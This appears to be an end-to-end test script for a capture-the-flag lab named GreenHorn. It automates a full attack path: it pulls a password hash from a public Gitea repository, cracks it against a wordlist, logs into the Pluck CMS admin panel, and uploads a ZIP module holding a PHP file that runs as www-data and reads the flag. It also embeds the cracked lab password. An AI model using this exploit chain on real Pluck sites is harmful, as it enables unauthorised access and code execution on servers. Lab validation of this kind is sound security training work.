#!/usr/bin/env python3
import hashlib
import io
import json
import os
import re
import zipfile
from pathlib import Path

import requests

ROOT = Path(__file__).resolve().parents[3]
LAB = ROOT / "labs" / "greenhorn"
manifest = json.loads((LAB / "flags" / "releases" / "0.1.0.json").read_text(encoding="utf-8"))
expected_flag = manifest["flags"]["web"]

host = os.environ.get("GREENHORN_HOST", "greenhorn.ttp")
http_port = int(os.environ.get("GREENHORN_HTTP_PORT", "80"))
gitea_port = int(os.environ.get("GREENHORN_GITEA_PORT", "3000"))
wordlist = Path(os.environ["GREENHORN_WORDLIST"])

base = f"http://{host}:{http_port}"
gitea = f"http://{host}:{gitea_port}"

session = requests.Session()
session.trust_env = False
session.headers.update({"Host": host})

home = session.get(base + "/", timeout=15)
assert home.status_code == 200 and "Welcome to GreenHorn" in home.text

junior_page = session.get(base + "/?file=a-new-developer-joins-the-team", timeout=15)
assert junior_page.status_code == 200 and "A New Developer Joins the Team" in junior_page.text

login_page = session.get(base + "/login.php", timeout=15)
assert login_page.status_code == 200 and "password" in login_page.text.lower()

gitea_home = session.get(gitea + "/", headers={"Host": f"{host}:{gitea_port}"}, timeout=20)
assert gitea_home.status_code == 200 and "Gitea" in gitea_home.text
assert "1.21.11" in gitea_home.text, "Gitea version footer was not visible"

repo_page = session.get(gitea + "/GreenAdmin/GreenHorn", headers={"Host": f"{host}:{gitea_port}"}, timeout=20)
assert repo_page.status_code == 200 and "GreenHorn" in repo_page.text

raw_hash = session.get(
    gitea + "/GreenAdmin/GreenHorn/raw/branch/main/data/settings/pass.php",
    headers={"Host": f"{host}:{gitea_port}"},
    timeout=15,
)
assert raw_hash.status_code == 200
match = re.search(r"\$ww\s*=\s*'([0-9a-f]{128})'", raw_hash.text)
assert match, "The public Gitea repository did not expose the Pluck SHA-512 hash"
password_hash = match.group(1)

# Recover the Pluck password with an offline SHA-512 dictionary check.
password = None
with wordlist.open("r", encoding="utf-8", errors="ignore") as candidates:
    for candidate in candidates:
        candidate = candidate.rstrip("\r\n")
        if candidate and hashlib.sha512(candidate.encode("utf-8")).hexdigest() == password_hash:
            password = candidate
            break

assert password == "iloveyou1", "The exposed Pluck SHA-512 hash was not recovered from the pinned runner-only wordlist"

login = session.post(
    base + "/login.php",
    data={"cont1": password, "bogus": "", "submit": "Login"},
    headers={"Referer": base + "/login.php"},
    allow_redirects=True,
    timeout=20,
)
assert login.status_code == 200

admin = session.get(
    base + "/admin.php?action=start",
    headers={"Referer": base + "/login.php"},
    timeout=15,
)
assert admin.status_code == 200 and "manage modules" in admin.text.lower()

installer = session.get(
    base + "/admin.php?action=installmodule",
    headers={"Referer": base + "/admin.php?action=start"},
    timeout=15,
)
assert installer.status_code == 200 and 'name="sendfile"' in installer.text

archive = io.BytesIO()
php_probe = """<?php
if (isset($_GET['cleanup'])) {
@unlink(__FILE__);
@rmdir(__DIR__);
@rmdir('/var/www/html/pluck/data/settings/modules/greenhorn-proof');
echo "cleaned";
exit;
}
echo posix_getpwuid(posix_geteuid())['name'] . "\\n";
readfile('/opt/greenhorn/flags/web.txt');
?>
"""
with zipfile.ZipFile(archive, "w", zipfile.ZIP_DEFLATED) as zipped:
    zipped.writestr("probe.php", php_probe)

uploaded = session.post(
    base + "/admin.php?action=installmodule",
    data={"submit": "Upload"},
    files={"sendfile": ("greenhorn-proof.zip", archive.getvalue(), "application/zip")},
    headers={"Referer": base + "/admin.php?action=installmodule"},
    allow_redirects=True,
    timeout=30,
)
assert uploaded.status_code == 200

probe_url = base + "/data/modules/greenhorn-proof/probe.php"
proof = session.get(probe_url, timeout=15)
assert proof.status_code == 200, f"Uploaded PHP probe returned HTTP {proof.status_code}; body={proof.text[:1000]!r}; upload_response={uploaded.text[:1000]!r}"
lines = proof.text.splitlines()
assert lines[0] == "www-data", proof.text
assert lines[1].strip() == expected_flag, "The player path did not retrieve the exact Web Flag"

cleanup = session.get(probe_url, params={"cleanup": "1"}, timeout=15)
assert cleanup.status_code == 200 and "cleaned" in cleanup.text
missing = session.get(probe_url, timeout=15)
assert missing.status_code == 404

print("GreenHorn Web E2E: Gitea disclosure -> Pluck login -> module upload -> www-data -> Web Flag: PASS")
